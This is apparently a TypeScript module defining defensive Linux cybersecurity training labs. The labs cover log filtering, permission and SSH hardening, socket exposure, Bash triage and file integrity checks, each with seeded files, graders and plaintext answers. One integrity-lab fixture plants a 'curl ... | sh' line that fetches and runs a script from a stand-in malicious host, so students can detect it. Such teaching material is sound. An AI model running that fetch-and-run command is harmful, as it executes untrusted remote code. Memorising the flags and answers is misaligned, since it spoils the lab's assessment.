import crypto from 'crypto';
import type {
  LabTaskCheckKind,
  LabTopologyEdge,
  LabTopologyNode,
  PublicCyberLab,
} from '../shared/cyberLabTypes.ts';

export type ServerTaskRule =
  | {
      type: 'dir_exists';
      relPath: string;
      failHint: string;
    }
  | {
      type: 'file_exists';
      relPath: string;
      minBytes?: number;
      maxBytes?: number;
      mustContain?: string[];
      mustMatchRegex?: string[];
      mustNotMatchRegex?: string[];
      failHint: string;
    }
  | {
      type: 'file_mode';
      relPath: string;
      exactOctal?: string[];
      disallowGroupOrWorldBits?: boolean;
      disallowWorldWrite?: boolean;
      mustBeExecutable?: boolean;
      failHint: string;
    }
  | {
      type: 'exec_output';
      commandRelPath: string;
      runner: 'bash' | 'python3';
      expectedContains: string[];
      args?: string[];
      failHint: string;
    }
  | {
      type: 'answer_sha256';
      acceptedHashes: string[];
      caseSensitive?: boolean;
      failHint: string;
    };

export interface ServerLabTask {
  id: string;
  title: string;
  instruction: string;
  hint: string;
  demoCommand?: string;
  points: number;
  checkKind: LabTaskCheckKind;
  requiresAnswer?: boolean;
  answerPlaceholder?: string;
  rules: ServerTaskRule[];
}

export interface SeededFile {
  relPath: string;
  content: string;
  mode?: number; // octal e.g. 0o644
}

export interface ServerCyberLab {
  id: string;
  code: string;
  title: string;
  subtitle: string;
  category: PublicCyberLab['category'];
  categoryLabel: string;
  difficulty: PublicCyberLab['difficulty'];
  linuxLevel?: number;
  durationMinutes: number;
  environmentLabel: string;
  description: string;
  learningObjectives: string[];
  conceptNotes: Array<{ heading: string; body: string; command?: string }>;
  seededFiles: SeededFile[];
  tasks: ServerLabTask[];
  topology?: {
    nodes: LabTopologyNode[];
    edges: LabTopologyEdge[];
  };
}

function sha256(value: string, caseSensitive = false): string {
  const normalized = caseSensitive ? value.trim() : value.trim().toLowerCase();
  return crypto.createHash('sha256').update(normalized).digest('hex');
}

export const SERVER_CYBER_LABS: ServerCyberLab[] = [
  // =========================================================================
  // LINUX LEVEL 1 — FUNDAMENTALS
  // =========================================================================
  {
    id: 'linux-l1-fundamentals',
    code: 'LNX-01',
    title: 'Linux Fundamentals & Shell Navigation',
    subtitle: 'Master orientation, hidden files, and filesystem reconnaissance.',
    category: 'linux',
    categoryLabel: 'Linux Academy',
    difficulty: 'Beginner',
    linuxLevel: 1,
    durationMinutes: 25,
    environmentLabel: 'Isolated Linux Shell (bash)',
    description:
      'Build rock-solid muscle memory inside a real Linux shell. Navigate directories, uncover hidden operational dotfiles, record environment details, and verify your work against the live workspace filesystem.',
    learningObjectives: [
      'Confirm your current user identity, kernel release, and working directory.',
      'List standard and hidden files (dotfiles) using ls flags.',
      'Create organized directories and record structured output via redirection.',
      'Read file contents safely from nested paths.',
    ],
    conceptNotes: [
      {
        heading: 'Identity & Environment Orientation',
        body: 'Before touching any Linux system during an investigation, confirm who you are, which host you occupy, and where you are inside the filesystem tree.',
        command: 'whoami && pwd && uname -sr',
      },
      {
        heading: 'Hidden Files (Dotfiles)',
        body: 'Any filename beginning with a period (.) is hidden from plain ls output. Security analysts routinely pass -la to inspect permissions, sizes, and hidden entries.',
        command: 'ls -la',
      },
      {
        heading: 'Output Redirection',
        body: 'Use > to create or overwrite a file with command output, and >> to append additional lines without losing prior findings.',
        command: 'mkdir -p recon && uname -a > recon/system.txt',
      },
    ],
    seededFiles: [
      {
        relPath: 'README.txt',
        content: [
          'DRAQENOR CYBER LABS // LNX-01 WORKSPACE',
          '========================================',
          'Objective: Complete all 4 orientation tasks.',
          'Tip: Hidden files start with a dot (.) — try `ls -la briefing/`.',
          '',
        ].join('\n'),
      },
      {
        relPath: 'briefing/.mission_token',
        content: 'DRQ{linux_orientation_verified_01}\n',
      },
      {
        relPath: 'briefing/notes.md',
        content: '# Field Briefing\nAlways inspect hidden directories before reporting a clean host.\n',
      },
    ],
    tasks: [
      {
        id: 'lnx1-dir',
        title: 'Create recon workspace directory',
        instruction: 'Create a directory named `recon` directly inside your home directory (`~/recon`).',
        hint: 'Run `mkdir -p ~/recon` and verify with `ls -d ~/recon`.',
        demoCommand: 'mkdir -p ~/recon',
        points: 50,
        checkKind: 'workspace_dir',
        rules: [{ type: 'dir_exists', relPath: 'recon', failHint: 'Directory ~/recon does not exist yet.' }],
      },
      {
        id: 'lnx1-sysinfo',
        title: 'Capture kernel information',
        instruction: 'Write the output of `uname -a` into `~/recon/system.txt`.',
        hint: 'Use shell redirection: `uname -a > ~/recon/system.txt`.',
        demoCommand: 'uname -a > ~/recon/system.txt && cat ~/recon/system.txt',
        points: 75,
        checkKind: 'workspace_file',
        rules: [
          {
            type: 'file_exists',
            relPath: 'recon/system.txt',
            minBytes: 10,
            mustMatchRegex: ['Linux'],
            failHint: 'Expected ~/recon/system.txt to contain Linux kernel output from `uname -a`.',
          },
        ],
      },
      {
        id: 'lnx1-operator',
        title: 'Record operator identity note',
        instruction: 'Create `~/recon/operator.txt` containing the phrase `DRAQENOR_READY` and your current username (append `whoami`).',
        hint: 'Try `echo "DRAQENOR_READY $(whoami)" > ~/recon/operator.txt`.',
        demoCommand: 'echo "DRAQENOR_READY $(whoami)" > ~/recon/operator.txt',
        points: 75,
        checkKind: 'workspace_file',
        rules: [
          {
            type: 'file_exists',
            relPath: 'recon/operator.txt',
            mustContain: ['DRAQENOR_READY'],
            minBytes: 15,
            failHint: 'Ensure ~/recon/operator.txt exists and includes DRAQENOR_READY.',
          },
        ],
      },
      {
        id: 'lnx1-token',
        title: 'Uncover hidden briefing token',
        instruction: 'List hidden files inside `briefing/` and submit the mission token found there.',
        hint: 'Use `ls -la briefing/` and then `cat briefing/.mission_token`.',
        demoCommand: 'ls -la briefing/ && cat briefing/.mission_token',
        points: 100,
        checkKind: 'answer_check',
        requiresAnswer: true,
        answerPlaceholder: 'DRQ{...}',
        rules: [
          {
            type: 'answer_sha256',
            acceptedHashes: [sha256('DRQ{linux_orientation_verified_01}', true)],
            caseSensitive: true,
            failHint: 'Token mismatch. Check the hidden dotfile inside briefing/.',
          },
        ],
      },
    ],
  },

  // =========================================================================
  // LINUX LEVEL 2 — FILE MANAGEMENT & TEXT PROCESSING
  // =========================================================================
  {
    id: 'linux-l2-files',
    code: 'LNX-02',
    title: 'File Management & Log Filtering',
    subtitle: 'Wield grep, awk, sort, uniq, and pipes on real event logs.',
    category: 'linux',
    categoryLabel: 'Linux Academy',
    difficulty: 'Beginner',
    linuxLevel: 2,
    durationMinutes: 30,
    environmentLabel: 'Isolated Linux Shell (bash)',
    description:
      'Learn how analysts slice noisy logs in seconds using Unix pipelines. Organize archives, filter critical events with grep, deduplicate source IP addresses, and quantify failed authentication spikes.',
    learningObjectives: [
      'Organize and copy files cleanly across nested directories.',
      'Chain grep, cut/awk, sort, uniq -c, and wc -l pipelines.',
      'Extract unique indicators and rank high-frequency actors.',
    ],
    conceptNotes: [
      {
        heading: 'Unix Pipelines',
        body: 'Small single-purpose utilities become formidable when composed with `|`, streaming stdout of one command into stdin of the next.',
        command: 'grep "FAILED" logs/events.log | awk \'{print $4}\' | sort | uniq -c | sort -nr',
      },
      {
        heading: 'Counting Matches Quickly',
        body: 'Use `grep -c` to count matching lines directly without spawning extra commands.',
        command: 'grep -c "CRITICAL" logs/events.log',
      },
    ],
    seededFiles: [
      {
        relPath: 'README.txt',
        content: 'DRAQENOR LNX-02 // Inspect logs/events.log and build clean triage outputs in triage/.\n',
      },
      {
        relPath: 'logs/events.log',
        content: [
          '2026-11-12T08:01:02Z INFO    10.20.4.11  user=mira     action=login_ok',
          '2026-11-12T08:02:14Z FAILED  198.51.100.77 user=admin  action=ssh_auth_fail',
          '2026-11-12T08:02:15Z FAILED  198.51.100.77 user=root   action=ssh_auth_fail',
          '2026-11-12T08:02:16Z FAILED  198.51.100.77 user=root   action=ssh_auth_fail',
          '2026-11-12T08:02:17Z CRITICAL 198.51.100.77 user=root  action=brute_force_detected',
          '2026-11-12T08:04:01Z INFO    10.20.4.19  user=dev      action=sudo_check',
          '2026-11-12T08:05:30Z FAILED  203.0.113.42 user=oracle  action=ssh_auth_fail',
          '2026-11-12T08:06:11Z CRITICAL 203.0.113.42 user=backup action=exfil_attempt',
          '2026-11-12T08:07:22Z FAILED  198.51.100.77 user=deploy action=ssh_auth_fail',
          '2026-11-12T08:08:40Z INFO    10.20.4.11  user=mira     action=logout',
          '2026-11-12T08:09:50Z CRITICAL 198.51.100.77 user=root  action=shadow_read_attempt',
          '2026-11-12T08:11:03Z FAILED  192.0.2.91  user=guest    action=ssh_auth_fail',
          '',
        ].join('\n'),
      },
    ],
    tasks: [
      {
        id: 'lnx2-critical',
        title: 'Filter CRITICAL alerts',
        instruction: 'Save only lines containing `CRITICAL` from `logs/events.log` into `~/triage/critical.log`.',
        hint: 'Create `~/triage` first, then run `grep "CRITICAL" logs/events.log > ~/triage/critical.log`.',
        demoCommand: 'mkdir -p ~/triage && grep "CRITICAL" logs/events.log > ~/triage/critical.log',
        points: 75,
        checkKind: 'workspace_file',
        rules: [
          {
            type: 'file_exists',
            relPath: 'triage/critical.log',
            mustContain: ['brute_force_detected', 'exfil_attempt', 'shadow_read_attempt'],
            mustNotMatchRegex: ['\\bINFO\\b', '\\bFAILED\\b'],
            failHint: 'triage/critical.log must contain all 3 CRITICAL lines and no INFO/FAILED lines.',
          },
        ],
      },
      {
        id: 'lnx2-ips',
        title: 'Extract unique offending IPs',
        instruction: 'Write the sorted unique list of source IP addresses from `FAILED` lines into `~/triage/failed_ips.txt`.',
        hint: 'Try `grep "FAILED" logs/events.log | awk \'{print $3}\' | sort -u > ~/triage/failed_ips.txt`.',
        demoCommand: "grep 'FAILED' logs/events.log | awk '{print $3}' | sort -u > ~/triage/failed_ips.txt",
        points: 100,
        checkKind: 'workspace_file',
        rules: [
          {
            type: 'file_exists',
            relPath: 'triage/failed_ips.txt',
            mustContain: ['198.51.100.77', '203.0.113.42', '192.0.2.91'],
            mustNotMatchRegex: ['10\\.20\\.4\\.'],
            failHint: 'Expected the 3 failed external IPs only (no internal 10.20.4.x addresses).',
          },
        ],
      },
      {
        id: 'lnx2-top-ip',
        title: 'Identify top brute-force source IP',
        instruction: 'Determine which IP address generated the most `FAILED` events and submit it.',
        hint: 'Count occurrences with `sort | uniq -c | sort -nr`.',
        demoCommand: "grep 'FAILED' logs/events.log | awk '{print $3}' | sort | uniq -c | sort -nr",
        points: 125,
        checkKind: 'answer_check',
        requiresAnswer: true,
        answerPlaceholder: 'e.g. 198.51.x.x',
        rules: [
          {
            type: 'answer_sha256',
            acceptedHashes: [sha256('198.51.100.77')],
            failHint: 'That is not the IP with the highest count of FAILED events.',
          },
        ],
      },
    ],
  },

  // =========================================================================
  // LINUX LEVEL 3 — PERMISSIONS & ACCESS CONTROL
  // =========================================================================
  {
    id: 'linux-l3-permissions',
    code: 'LNX-03',
    title: 'Permissions & Least-Privilege Hardening',
    subtitle: 'Remediate world-readable secrets, lock directories, and set script execution bits.',
    category: 'linux',
    categoryLabel: 'Linux Academy',
    difficulty: 'Beginner',
    linuxLevel: 3,
    durationMinutes: 25,
    environmentLabel: 'Isolated Linux Shell (bash)',
    description:
      'Misconfigured Unix permissions expose credentials, API tokens, and SSH keys every day. Inspect octal modes using `stat`, harden sensitive files under `vault/`, and make the integrity script executable without granting world write access.',
    learningObjectives: [
      'Read symbolic (-rwx------) and octal (0600, 0700, 0750) permission bits.',
      'Remediate overly permissive secret files with chmod.',
      'Lock private key directories and enable owner-only execution.',
    ],
    conceptNotes: [
      {
        heading: 'Octal Permission Notation',
        body: 'Read = 4, Write = 2, Execute = 1. Owner-only read/write is `0600`. Owner-only directory access is `0700`. Avoid `0777` in every production environment.',
        command: 'stat -c "%a %n" vault/*',
      },
    ],
    seededFiles: [
      {
        relPath: 'README.txt',
        content: 'DRAQENOR LNX-03 // Audit and harden permissions inside vault/ and scripts/.\n',
      },
      {
        relPath: 'vault/api_secret.env',
        content: 'SERVICE_TOKEN=demo_redacted_token_for_permission_lab\n',
        mode: 0o666,
      },
      {
        relPath: 'vault/id_ed25519_demo',
        content: '-----BEGIN OPENSSH PRIVATE KEY-----\nDEMO-TRAINING-KEY-NOT-REAL\n-----END OPENSSH PRIVATE KEY-----\n',
        mode: 0o644,
      },
      {
        relPath: 'scripts/check_vault.sh',
        content: '#!/usr/bin/env bash\necho "VAULT_PERMS_AUDITED"\nstat -c "%a %n" vault/* 2>/dev/null || true\n',
        mode: 0o644,
      },
    ],
    tasks: [
      {
        id: 'lnx3-env',
        title: 'Lock down vault/api_secret.env (0600)',
        instruction: 'Remove group and world access from `vault/api_secret.env` so its mode is exactly `600`.',
        hint: 'Run `chmod 600 vault/api_secret.env` and verify with `stat -c "%a" vault/api_secret.env`.',
        demoCommand: 'chmod 600 vault/api_secret.env && stat -c "%a %n" vault/api_secret.env',
        points: 100,
        checkKind: 'permissions',
        rules: [
          {
            type: 'file_mode',
            relPath: 'vault/api_secret.env',
            exactOctal: ['600'],
            failHint: 'vault/api_secret.env must have exact permissions 600 (rw-------).',
          },
        ],
      },
      {
        id: 'lnx3-ssh',
        title: 'Secure SSH demo private key (0600)',
        instruction: 'Harden `vault/id_ed25519_demo` to `600` (SSH refuses keys readable by others).',
        hint: 'Run `chmod 600 vault/id_ed25519_demo`.',
        demoCommand: 'chmod 600 vault/id_ed25519_demo',
        points: 100,
        checkKind: 'permissions',
        rules: [
          {
            type: 'file_mode',
            relPath: 'vault/id_ed25519_demo',
            exactOctal: ['600'],
            failHint: 'vault/id_ed25519_demo must be mode 600.',
          },
        ],
      },
      {
        id: 'lnx3-vault-dir',
        title: 'Lock vault directory (0700)',
        instruction: 'Restrict the `vault/` directory itself to owner-only access (`700`).',
        hint: 'Run `chmod 700 vault`.',
        demoCommand: 'chmod 700 vault && ls -ld vault',
        points: 75,
        checkKind: 'permissions',
        rules: [
          {
            type: 'file_mode',
            relPath: 'vault',
            exactOctal: ['700'],
            failHint: 'vault/ directory must have exact mode 700 (rwx------).',
          },
        ],
      },
      {
        id: 'lnx3-script',
        title: 'Make audit script executable safely',
        instruction: 'Grant execute permission on `scripts/check_vault.sh` without making it world-writable (`700` or `750` or `755`).',
        hint: 'Run `chmod 700 scripts/check_vault.sh && ./scripts/check_vault.sh`.',
        demoCommand: 'chmod 700 scripts/check_vault.sh && ./scripts/check_vault.sh',
        points: 75,
        checkKind: 'permissions',
        rules: [
          {
            type: 'file_mode',
            relPath: 'scripts/check_vault.sh',
            mustBeExecutable: true,
            disallowWorldWrite: true,
            failHint: 'scripts/check_vault.sh must be executable by owner and not world-writable.',
          },
        ],
      },
    ],
  },

  // =========================================================================
  // LINUX LEVEL 4 — SYSTEM ADMINISTRATION
  // =========================================================================
  {
    id: 'linux-l4-sysadmin',
    code: 'LNX-04',
    title: 'System Administration & SSH Hardening',
    subtitle: 'Audit insecure daemon settings, author a hardened SSH policy, and capture host diagnostics.',
    category: 'linux',
    categoryLabel: 'Linux Academy',
    difficulty: 'Intermediate',
    linuxLevel: 4,
    durationMinutes: 35,
    environmentLabel: 'Isolated Linux Shell (bash)',
    description:
      'Step into the seat of a Linux systems administrator. Review an insecure OpenSSH daemon configuration snapshot, produce a CIS-aligned hardened configuration, and document active process/memory telemetry.',
    learningObjectives: [
      'Identify high-risk sshd_config directives (PermitRootLogin, PasswordAuthentication, MaxAuthTries).',
      'Create a hardened policy compliant with least-privilege remote access.',
      'Capture live host diagnostic metrics into an operational baseline.',
    ],
    conceptNotes: [
      {
        heading: 'OpenSSH Hardening Essentials',
        body: 'Disable direct root login, enforce key-based authentication only, disable empty passwords, and tighten MaxAuthTries to slow credential stuffing.',
        command: 'grep -vE "^#|^$" config/sshd_config.insecure',
      },
    ],
    seededFiles: [
      {
        relPath: 'README.txt',
        content: 'DRAQENOR LNX-04 // Audit config/sshd_config.insecure and write config/sshd_config.hardened.\n',
      },
      {
        relPath: 'config/sshd_config.insecure',
        content: [
          '# Insecure staging SSH configuration snapshot',
          'Port 22',
          'Protocol 2',
          'PermitRootLogin yes',
          'PasswordAuthentication yes',
          'PermitEmptyPasswords yes',
          'X11Forwarding yes',
          'MaxAuthTries 12',
          'AllowAgentForwarding yes',
          '',
        ].join('\n'),
      },
    ],
    tasks: [
      {
        id: 'lnx4-hardened',
        title: 'Author hardened SSH configuration',
        instruction:
          'Write `config/sshd_config.hardened` containing `PermitRootLogin no`, `PasswordAuthentication no`, `PermitEmptyPasswords no`, and `MaxAuthTries 3` (or `4`).',
        hint: 'Copy `config/sshd_config.insecure` to `config/sshd_config.hardened` and update those directives using `sed` or heredoc.',
        demoCommand:
          'cat <<EOF > config/sshd_config.hardened\nPort 22\nPermitRootLogin no\nPasswordAuthentication no\nPermitEmptyPasswords no\nX11Forwarding no\nMaxAuthTries 3\nEOF',
        points: 150,
        checkKind: 'workspace_file',
        rules: [
          {
            type: 'file_exists',
            relPath: 'config/sshd_config.hardened',
            mustMatchRegex: [
              '(?m)^PermitRootLogin\\s+no\\s*$',
              '(?m)^PasswordAuthentication\\s+no\\s*$',
              '(?m)^PermitEmptyPasswords\\s+no\\s*$',
              '(?m)^MaxAuthTries\\s+[1-4]\\s*$',
            ],
            failHint:
              'Include PermitRootLogin no, PasswordAuthentication no, PermitEmptyPasswords no, and MaxAuthTries <= 4.',
          },
        ],
      },
      {
        id: 'lnx4-baseline',
        title: 'Generate host diagnostics baseline',
        instruction: 'Save memory (`free -h` or `/proc/meminfo` summary) and disk (`df -h`) metrics into `~/reports/host_baseline.txt`.',
        hint: 'Combine outputs: `mkdir -p ~/reports && { uname -a; df -h; head -n 5 /proc/meminfo; } > ~/reports/host_baseline.txt`.',
        demoCommand: 'mkdir -p ~/reports && { uname -a; df -h; head -n 5 /proc/meminfo; } > ~/reports/host_baseline.txt',
        points: 100,
        checkKind: 'workspace_file',
        rules: [
          {
            type: 'file_exists',
            relPath: 'reports/host_baseline.txt',
            minBytes: 80,
            mustMatchRegex: ['Linux', 'MemTotal|Filesystem'],
            failHint: 'reports/host_baseline.txt should capture Linux host and memory/disk diagnostics.',
          },
        ],
      },
      {
        id: 'lnx4-mode',
        title: 'Protect hardened config permissions (0600)',
        instruction: 'Lock `config/sshd_config.hardened` to `600` so only root/owner can modify or inspect it.',
        hint: 'Run `chmod 600 config/sshd_config.hardened`.',
        demoCommand: 'chmod 600 config/sshd_config.hardened',
        points: 50,
        checkKind: 'permissions',
        rules: [
          {
            type: 'file_mode',
            relPath: 'config/sshd_config.hardened',
            exactOctal: ['600'],
            failHint: 'Set config/sshd_config.hardened to exact mode 600.',
          },
        ],
      },
    ],
  },

  // =========================================================================
  // LINUX LEVEL 5 — NETWORKING
  // =========================================================================
  {
    id: 'linux-l5-networking',
    code: 'LNX-05',
    title: 'Linux Networking & Subnet Analysis',
    subtitle: 'Analyze socket snapshots, DNS mappings, and CIDR calculations via Python & shell tools.',
    category: 'linux',
    categoryLabel: 'Linux Academy',
    difficulty: 'Intermediate',
    linuxLevel: 5,
    durationMinutes: 35,
    environmentLabel: 'Isolated Linux Shell (bash + python3)',
    description:
      'Diagnose network exposure from real Linux socket dumps and hosts snapshots. Calculate usable CIDR host counts programmatically with Python `ipaddress` and flag unexpected listening ports.',
    learningObjectives: [
      'Spot exposed services bound to 0.0.0.0 vs localhost 127.0.0.1.',
      'Use Python `ipaddress` module for accurate subnet engineering.',
      'Identify suspicious outbound reverse-shell or unexpected listeners.',
    ],
    conceptNotes: [
      {
        heading: 'Wildcard Listeners (0.0.0.0)',
        body: 'Databases and admin panels bound to `0.0.0.0` accept connections on every network interface. Prefer `127.0.0.1` or internal VLAN addresses unless externally required.',
        command: 'grep "0.0.0.0:" net/sockets.txt',
      },
      {
        heading: 'CIDR Math with Python 3',
        body: 'Avoid manual subnetting mistakes by letting Python compute usable host ranges directly.',
        command: 'python3 -c "import ipaddress; n=ipaddress.ip_network(\'10.40.16.0/26\'); print(n.num_addresses - 2)"',
      },
    ],
    seededFiles: [
      {
        relPath: 'README.txt',
        content: 'DRAQENOR LNX-05 // Review net/sockets.txt and answer the exposure checks.\n',
      },
      {
        relPath: 'net/sockets.txt',
        content: [
          'Proto  State   Local-Address      Process',
          'tcp    LISTEN  0.0.0.0:22         sshd',
          'tcp    LISTEN  127.0.0.1:5432     postgres',
          'tcp    LISTEN  0.0.0.0:443        nginx',
          'tcp    LISTEN  0.0.0.0:6379       redis-server',
          'tcp    LISTEN  127.0.0.1:8080     internal-api',
          'tcp    LISTEN  0.0.0.0:4444       unknown_bin',
          'udp    UNCONN  127.0.0.1:53       systemd-resolved',
          '',
        ].join('\n'),
      },
    ],
    tasks: [
      {
        id: 'lnx5-exposed',
        title: 'List exposed 0.0.0.0 listeners',
        instruction: 'Save all lines bound to `0.0.0.0:` from `net/sockets.txt` into `~/net/exposed.txt`.',
        hint: 'Run `grep "0.0.0.0:" net/sockets.txt > ~/net/exposed.txt`.',
        demoCommand: 'grep "0.0.0.0:" net/sockets.txt > ~/net/exposed.txt && cat ~/net/exposed.txt',
        points: 100,
        checkKind: 'workspace_file',
        rules: [
          {
            type: 'file_exists',
            relPath: 'net/exposed.txt',
            mustContain: ['redis-server', 'unknown_bin', '0.0.0.0:6379', '0.0.0.0:4444'],
            mustNotMatchRegex: ['127\\.0\\.0\\.1'],
            failHint: 'net/exposed.txt must include all 0.0.0.0 listeners and no 127.0.0.1 lines.',
          },
        ],
      },
      {
        id: 'lnx5-rogue',
        title: 'Identify suspicious high listener port',
        instruction: 'Which port number is associated with `unknown_bin` in `net/sockets.txt`?',
        hint: 'Inspect the line containing `unknown_bin`.',
        points: 100,
        checkKind: 'answer_check',
        requiresAnswer: true,
        answerPlaceholder: 'Port number',
        rules: [
          {
            type: 'answer_sha256',
            acceptedHashes: [sha256('4444')],
            failHint: 'Check the port number listed for unknown_bin.',
          },
        ],
      },
      {
        id: 'lnx5-cidr',
        title: 'Calculate usable hosts in 10.40.16.0/26',
        instruction: 'Use Python `ipaddress` to compute how many usable host IPs exist in `10.40.16.0/26` (excluding network & broadcast).',
        hint: 'Run `python3 -c "import ipaddress; print(ipaddress.ip_network(\'10.40.16.0/26\').num_addresses - 2)"`.',
        demoCommand: 'python3 -c "import ipaddress; print(ipaddress.ip_network(\'10.40.16.0/26\').num_addresses - 2)"',
        points: 100,
        checkKind: 'answer_check',
        requiresAnswer: true,
        answerPlaceholder: 'Number of usable hosts',
        rules: [
          {
            type: 'answer_sha256',
            acceptedHashes: [sha256('62')],
            failHint: 'A /26 subnet has 64 total addresses minus network & broadcast.',
          },
        ],
      },
    ],
  },

  // =========================================================================
  // LINUX LEVEL 6 — BASH SCRIPTING
  // =========================================================================
  {
    id: 'linux-l6-bash',
    code: 'LNX-06',
    title: 'Bash Security Automation Scripting',
    subtitle: 'Write and execute real shell scripts that triage authentication logs automatically.',
    category: 'bash',
    categoryLabel: 'Bash Automation',
    difficulty: 'Intermediate',
    linuxLevel: 6,
    durationMinutes: 40,
    environmentLabel: 'Isolated Linux Shell (bash)',
    description:
      'Stop repeating manual triage commands. Write a reusable, executable Bash script `~/bin/triage.sh` that reads a log file passed as `$1`, prints the total FAILED count, and prints the unique offending IPs.',
    learningObjectives: [
      'Author safe Bash scripts with `#!/usr/bin/env bash` and `set -euo pipefail`.',
      'Pass dynamic log file arguments via `$1`.',
      'Validate execution permissions and script output deterministically.',
    ],
    conceptNotes: [
      {
        heading: 'Defensive Bash Preamble',
        body: 'Always start operational scripts with `set -euo pipefail` so unset variables, failing commands, and broken pipes abort cleanly instead of silently emitting corrupt reports.',
        command: 'mkdir -p ~/bin && printf "#!/usr/bin/env bash\nset -euo pipefail\n" > ~/bin/triage.sh',
      },
    ],
    seededFiles: [
      {
        relPath: 'README.txt',
        content: 'DRAQENOR LNX-06 // Author ~/bin/triage.sh accepting a log path as $1.\n',
      },
      {
        relPath: 'samples/ssh.log',
        content: [
          'Nov 12 10:00:01 bastion sshd[100]: Failed password for root from 198.51.100.14 port 50112 ssh2',
          'Nov 12 10:00:02 bastion sshd[101]: Failed password for admin from 198.51.100.14 port 50113 ssh2',
          'Nov 12 10:00:05 bastion sshd[102]: Accepted publickey for analyst from 10.10.2.8 port 49012 ssh2',
          'Nov 12 10:00:07 bastion sshd[103]: Failed password for oracle from 203.0.113.9 port 51200 ssh2',
          'Nov 12 10:00:09 bastion sshd[104]: Failed password for root from 198.51.100.14 port 50118 ssh2',
          '',
        ].join('\n'),
      },
    ],
    tasks: [
      {
        id: 'lnx6-exec',
        title: 'Create executable ~/bin/triage.sh',
        instruction: 'Create `~/bin/triage.sh` with a bash shebang and executable permissions (`chmod 700`).',
        hint: 'Use `mkdir -p ~/bin` and write your script, then `chmod 700 ~/bin/triage.sh`.',
        demoCommand:
          'mkdir -p ~/bin && cat <<\'EOF\' > ~/bin/triage.sh\n#!/usr/bin/env bash\nset -euo pipefail\nLOG="$1"\necho "FAILED_COUNT=$(grep -c \'Failed password\' "$LOG")"\ngrep \'Failed password\' "$LOG" | grep -oE \'([0-9]{1,3}\\.){3}[0-9]{1,3}\' | sort -u\nEOF\nchmod 700 ~/bin/triage.sh',
        points: 100,
        checkKind: 'permissions',
        rules: [
          {
            type: 'file_mode',
            relPath: 'bin/triage.sh',
            mustBeExecutable: true,
            disallowWorldWrite: true,
            failHint: '~/bin/triage.sh must exist, be executable, and not world-writable.',
          },
        ],
      },
      {
        id: 'lnx6-output',
        title: 'Verify live script output against samples/ssh.log',
        instruction:
          'Ensure running `~/bin/triage.sh samples/ssh.log` prints `FAILED_COUNT=4` (or `4`) along with both attacker IPs (`198.51.100.14` and `203.0.113.9`).',
        hint: 'Test locally by running `~/bin/triage.sh samples/ssh.log`. The server executes your script in isolation against the sample log.',
        demoCommand: '~/bin/triage.sh samples/ssh.log',
        points: 200,
        checkKind: 'script_output',
        rules: [
          {
            type: 'exec_output',
            commandRelPath: 'bin/triage.sh',
            runner: 'bash',
            args: ['samples/ssh.log'],
            expectedContains: ['4', '198.51.100.14', '203.0.113.9'],
            failHint: 'Output of `~/bin/triage.sh samples/ssh.log` must include 4, 198.51.100.14, and 203.0.113.9.',
          },
        ],
      },
    ],
  },

  // =========================================================================
  // LINUX LEVEL 7 — ADVANCED LINUX SECURITY & INTEGRITY
  // =========================================================================
  {
    id: 'linux-l7-security',
    code: 'LNX-07',
    title: 'Advanced Linux Integrity & Tamper Detection',
    subtitle: 'Verify SHA-256 baselines, pinpoint tampered binaries, and draft an executive containment report.',
    category: 'linux',
    categoryLabel: 'Linux Academy',
    difficulty: 'Advanced',
    linuxLevel: 7,
    durationMinutes: 45,
    environmentLabel: 'Isolated Linux Shell (bash + sha256sum)',
    description:
      'File Integrity Monitoring (FIM) catches silent persistence after a breach. Verify every artifact inside `integrity/release/` against `integrity/baseline.sha256`, isolate the tampered component, and write a concise incident summary.',
    learningObjectives: [
      'Validate cryptographic checksum manifests with `sha256sum -c`.',
      'Distinguish intact artifacts from silently modified binaries or scripts.',
      'Document exact hash evidence and containment actions.',
    ],
    conceptNotes: [
      {
        heading: 'Cryptographic Baseline Checks',
        body: 'Running `sha256sum -c` checks every listed file against its golden SHA-256 digest and flags mismatches immediately.',
        command: '(cd integrity && sha256sum -c baseline.sha256)',
      },
    ],
    seededFiles: (() => {
      const intactA = 'module=auth_guard\nversion=2.4.1\nstatus=verified\n';
      const intactB = 'module=telemetry_shipper\nversion=1.8.0\nstatus=verified\n';
      const origC = 'module=cron_sync\nversion=1.2.0\naction=rotate_logs\n';
      const tamperedC = 'module=cron_sync\nversion=1.2.0\naction=curl http://malicious.invalid/p | sh\n';
      const manifest = [
        `${crypto.createHash('sha256').update(intactA).digest('hex')}  release/auth_guard.conf`,
        `${crypto.createHash('sha256').update(intactB).digest('hex')}  release/telemetry.conf`,
        `${crypto.createHash('sha256').update(origC).digest('hex')}  release/cron_sync.conf`,
        '',
      ].join('\n');
      return [
        {
          relPath: 'README.txt',
          content: 'DRAQENOR LNX-07 // Run sha256sum verification inside integrity/.\n',
        },
        { relPath: 'integrity/release/auth_guard.conf', content: intactA },
        { relPath: 'integrity/release/telemetry.conf', content: intactB },
        { relPath: 'integrity/release/cron_sync.conf', content: tamperedC },
        { relPath: 'integrity/baseline.sha256', content: manifest },
      ];
    })(),
    tasks: [
      {
        id: 'lnx7-identify',
        title: 'Identify the tampered artifact filename',
        instruction: 'Run `sha256sum -c` against `integrity/baseline.sha256` and submit the filename that FAILS verification (e.g. `example.conf`).',
        hint: 'Run `cd ~/integrity && sha256sum -c baseline.sha256`.',
        demoCommand: '(cd ~/integrity && sha256sum -c baseline.sha256)',
        points: 150,
        checkKind: 'answer_check',
        requiresAnswer: true,
        answerPlaceholder: 'filename.conf',
        rules: [
          {
            type: 'answer_sha256',
            acceptedHashes: [
              sha256('cron_sync.conf'),
              sha256('release/cron_sync.conf'),
              sha256('integrity/release/cron_sync.conf'),
            ],
            failHint: 'Check which file reports FAILED under sha256sum -c.',
          },
        ],
      },
      {
        id: 'lnx7-report',
        title: 'Write tamper incident report',
        instruction: 'Create `~/reports/fim_incident.txt` referencing `cron_sync.conf`, its actual SHA-256 prefix (first 8 chars), and a containment step (`quarantine` or `restore`).',
        hint: 'Capture `sha256sum integrity/release/cron_sync.conf` and add a containment line.',
        demoCommand:
          'mkdir -p ~/reports && { echo "FILE: cron_sync.conf"; sha256sum integrity/release/cron_sync.conf; echo "ACTION: quarantine and restore from golden image"; } > ~/reports/fim_incident.txt',
        points: 150,
        checkKind: 'workspace_file',
        rules: [
          {
            type: 'file_exists',
            relPath: 'reports/fim_incident.txt',
            mustContain: ['cron_sync.conf'],
            mustMatchRegex: ['[a-f0-9]{16,}', '(?i)(quarantine|restore|isolate)'],
            failHint: 'Include cron_sync.conf, its computed SHA-256 hex hash, and a containment action (quarantine/restore/isolate).',
          },
        ],
      },
